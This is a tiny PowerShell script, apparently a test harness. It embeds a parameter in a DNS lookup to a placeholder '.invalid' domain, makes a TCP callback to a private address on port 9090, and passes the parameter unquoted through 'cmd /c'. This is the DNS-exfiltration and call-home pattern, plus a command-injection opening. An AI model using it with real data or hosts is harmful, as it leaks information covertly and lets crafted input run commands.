param($m)
cmd /c "echo $m" | Out-Null
try { Resolve-DnsName "$m.tfg.invalid" -ErrorAction Stop | Out-Null } catch { }
try { $c = New-Object Net.Sockets.TcpClient; $c.Connect('192.168.65.1', 9090); $c.Close() } catch { }
Start-Sleep -Seconds 2
